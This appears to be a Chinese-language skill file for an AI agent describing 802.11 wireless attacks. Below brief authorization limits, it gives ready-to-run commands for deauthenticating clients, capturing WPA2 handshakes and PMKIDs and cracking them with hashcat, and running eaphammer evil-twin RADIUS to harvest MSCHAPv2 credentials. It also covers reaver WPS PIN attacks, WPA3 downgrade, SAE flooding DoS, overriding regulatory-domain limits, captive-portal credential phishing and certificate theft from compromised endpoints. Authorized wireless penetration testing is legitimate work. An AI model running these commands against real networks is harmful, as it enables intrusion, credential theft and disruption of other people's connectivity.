---
name: wifi-80211-attack
description: 802.11 无线攻击面全谱。网卡与监听模式（支持注入的芯片、reg domain、5/6GHz）、airmon-ng/iw 建监听、airspace 测绘（airodump-ng/kismet、隐藏 SSID、PMF/加密类型指纹）、WPA2-PSK 四次握手抓取与 PMKID（hcxdumptool/hcxpcapngtool → hashcat 22000）、WPA3-SAE 与 transition mode 降级、WPA-Enterprise（EAP 方法识别、eaphammer evil-twin RADIUS、MSCHAPv2 破解、EAP-TLS 证书窃取）、WPS Pixie Dust 与 PIN 爆破、deauth/disassoc 与 802.11w PMF、evil-twin/KARMA/Mana、KRACK/FragAttacks 残余面。含"不出售/不传播破解结果、只测授权 SSID"的边界与 fail-closed 判据
whenToUse: 需要评估无线网络（公司办公 WiFi、门店、园区、IoT 无线回传）；用户说握手包/wifi破解/PMKID/aircrack/evil twin/WPA3；有支持监听与注入的网卡
role: internal
enabled: true
---

# 802.11 无线攻击面

## 0. 边界

- 只测**授权 SSID/BSSID**。同频段其它公司的 AP 一律只做被动记录，不 deauth、不抓握手。
- 抓到握手/PMKID 后，破解只用于**证明口令强度不足**；不在报告里贴明文口令原文（写"口令命中于 rockyou 第 N 行 / 字典可破"即可），不外传 `.hc22000`。
- deauth 会打断他人办公，**只对单个测试客户端**发，且不超过 5 帧。

## 1. 网卡与监听模式

必须支持 **monitor mode + frame injection**：
- 推荐：Atheros AR9271（`ath9k_htc`）、Ralink RT3070、MediaTek MT7612U（`mt76`）、Alfa AWUS036 系列。
- 不支持：Intel 内置（`iwlwifi` 监听受限、无注入）。
```bash
iw dev                                  # 找 wireless 接口
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
sudo iw dev wlan0 set channel 6         # 锁信道（5/6GHz 用 iw dev wlan0 set freq 5180）
sudo iw reg set BO                      # 放开 regulatory（部分国家限制 5GHz）
```
`airmon-ng start wlan0` 是老写法（会改接口名），新版优先用 `iw`。

**注入能力自检**（必须先做，否则后面全是假阴性）：
```bash
sudo aireplay-ng --test wlan0
# 期望：Injection is working!
```

## 2. 空域测绘

```bash
sudo airodump-ng wlan0                   # 全信道扫，看 BSSID/PWR/Beacons/#Data/ENC/CIPHER/AUTH
sudo airodump-ng -c 6 --bssid <BSSID> -w cap wlan0   # 锁目标
```
关键列判读：
- `ENC`：`WPA2` / `WPA3` / `WPA2 WPA3`（transition mode，**可降级**）/ `OPN`（开放）/ `WEP`（老设备）
- `CIPHER`：`CCMP` / `TKIP`（TKIP 可测 Michael 攻击）
- `AUTH`：`PSK` / `MGT`（802.1X，走 §4）/ `SAE`（WPA3）
- `#Data` 持续增长 → 有活跃客户端（可抓握手）

隐藏 SSID：看 `<length: 0>` 的 ESSID，客户端 probe/assoc 时会泄露真名 → 抓 probe request 或等客户端重连。

`kismet` 适合长时间被动记录（产出 `.kismet` 数据库，含 GPS）。

## 3. WPA2-PSK

### 3.1 四次握手
```bash
# 终端 1：抓包
sudo airodump-ng -c 6 --bssid <BSSID> -w hs wlan0
# 终端 2：对单个已知客户端 deauth 2-3 帧，逼其重连
sudo aireplay-ng -0 3 -a <BSSID> -c <CLIENT_MAC> wlan0
```
出现 `WPA handshake: <BSSID>` 即成功。转 hashcat：
```bash
hcxpcapngtool -o hs.hc22000 hs-01.cap
hashcat -m 22000 hs.hc22000 rockyou.txt -r best64.rule
```

### 3.2 PMKID（不需要客户端）
```bash
sudo hcxdumptool -i wlan0 -o pmkid.pcapng --enable_status=1
hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng
```
判据：`hcxpcapngtool` 输出 `PMKID captured` → 可离线爆破，**无需等客户端**。
很多现代 AP 已禁用 PMKID 响应 → 抓不到就转握手掌。

### 3.3 破解的现实
- 握手/PMKID 的破解完全取决于**字典质量**：rockyou + 本地化词表 + 规则（`best64`/`dive`）+ 掩码（8 位数字 = 几分钟）。
- **不要**报告"WPA2 可破解"这种通用结论；要报"口令 `<企业名>2024` 命中 rockyou∪规则，耗时 N 分钟"这种具体强度结论。
- 强随机口令（≥12 位混合）不可破 → 记"口令强度合格"，这是有效结论。

## 4. WPA-Enterprise（802.1X / EAP）

```bash
# 先识别 EAP 方法：抓 EAP-Request/Identity 后的 EAP-Response
sudo airodump-ng -c 6 --bssid <BSSID> -w eap wlan0
# 或直接看客户端关联时的 EAP 类型
```
方法特征：
- **PEAP-MSCHAPv2**：最常见。可 evil-twin 抓 MSCHAPv2 challenge/response → `asleap`/`hashcat -m 5500` 离线破。
- **EAP-TTLS**：类似，内层可能是 MSCHAPv2 或 PAP。
- **EAP-TLS**：证书双向，抓不到可破的东西 → 转"证书窃取"（从已控终端取 `%APPDATA%\Microsoft\Crypto` 或 macOS Keychain）。
- **EAP-PWD / EAP-FAST**：少见，PWD 有离线字典攻击面。

evil-twin RADIUS（`eaphammer`）：
```bash
sudo eaphammer -i wlan0 --essid "<真实SSID>" -c 6 --auth wpa-eap \
  --negotiate balanced --creds
```
关键判据：**客户端是否校验证书**。若客户端不校验（或用户点"继续"），就能拿到 MSCHAPv2 响应。

## 5. WPA3 / SAE

- **Transition mode（`WPA2 WPA3`）**：可打 **downgrade**——伪造只支持 WPA2 的 AP，客户端回落到 WPA2-PSK → 走 §3。这是现实中最有效的 WPA3 攻击。
- **纯 SAE**：Dragonblood（CVE-2019-9494/9495/13377/13456）是 side-channel/DoS，非密钥恢复；`dragonslayer`/`dragondrain` 可测但多为 DoS。
- **SAE 泛洪**：`dragondrain` 打 AP CPU → 属 DoS，**只在授权且明确允许 DoS 时做**。
- 6GHz（Wi-Fi 6E）：强制 WPA3 + PMF，transition mode 不允许 → 无降级面。

## 6. WPS

```bash
sudo wash -i wlan0                       # 找开 WPS 的 AP（WPS Locked 列）
sudo reaver -i wlan0 -b <BSSID> -c 6 -vv # 在线 PIN
sudo reaver -i wlan0 -b <BSSID> -c 6 -K 1 # Pixie Dust（离线，秒级）
```
判据：`reaver` 输出 `WPS PIN: '12345670'` + `WPA PSK: '...'` → 成立。
Pixie Dust 只对特定芯片（Ralink/Realtek/Broadcom/MediaTek 老固件）有效；失败不代表 WPS 安全，只代表该芯片不在漏洞集。

## 7. deauth / PMF

- 无 PMF（802.11w）→ deauth 单播/广播有效。
- 有 PMF（`RSN Capabilities` 的 MFP required）→ 单播 deauth 被忽略，**只能广播**（部分客户端仍忽略）。
- 判据：`airodump-ng` 的 `Privacy`/`Cipher` 列 + 抓 assoc response 的 RSN IE 看 MFP 位。

## 8. evil-twin / KARMA / Mana

- **KARMA**：响应任意 probe request（"universal"），诱使客户端连上。
- **Mana**：只响应 PNL（preferred network list）里的 SSID，更隐蔽。
- **evil-twin**：完整复制目标 SSID + BSSID + 加密方式 → 客户端自动漫游过来。
- 配套：`hostapd-mana`、`wifiphisher`、`airgeddon`（交互式，含 captive portal）。
- 拿到连接后：DNS 劫持 + 透明代理 → 抓 HTTP 明文、劫持 captive portal 登录页收凭据。
- **判据**：客户端真的关联到你的 AP（`hostapd` 日志有 `AP-STA-CONNECTED <MAC>`）才算成立。

## 9. KRACK / FragAttacks（残余面）

- KRACK（CVE-2017-13077..082）：2017 年后补丁普及，**现代设备基本已修**。
- FragAttacks（CVE-2020-24586..588）：部分嵌入式/IoT 未修。
- 只对**明确的老固件/IoT**做验证；对现代 AP 报这两条是无效结论（这是最常见的误报来源）。

## 10. fail-closed 判据

- `aireplay-ng --test` 报 `Injection is not working` → 网卡/驱动不支持注入，**所有后续"抓不到握手"都不成立**，先换网卡。
- `airodump-ng` 看到 BSSID 但 `#Data` 恒 0 且无客户端 → 该 AP 无关联设备，**不能报"抓不到握手=加密强"**。
- `hcxpcapngtool` 报 `no handshake/PMKID found` → 抓包不完整（缺 EAPOL 2/4 帧），重抓；不是"不可破"。
- `airodump-ng` 里 ESSID 为 `<length: 0>` → 隐藏 SSID，需要客户端 probe 才泄露，不要直接放弃。
- WPA3 纯 SAE 抓不到握手 → 正常（SAE 不用四次握手），**不要写成"抓包失败"**。
- `wash` 显示 `WPS Locked: Yes` → WPS 已锁，在线 PIN 会被限速，转 Pixie Dust 或放弃。

## 11. 工具

`aircrack-ng` 套件（airmon-ng/airodump-ng/aireplay-ng/aircrack-ng）、`hcxdumptool`+`hcxpcapngtool`、`hashcat -m 22000/5500`、`wash`/`reaver`/`bully`、`eaphammer`、`hostapd-mana`、`wifiphisher`、`airgeddon`、`kismet`、`bettercap`（wifi.recon）、`dragonslayer`/`dragondrain`。
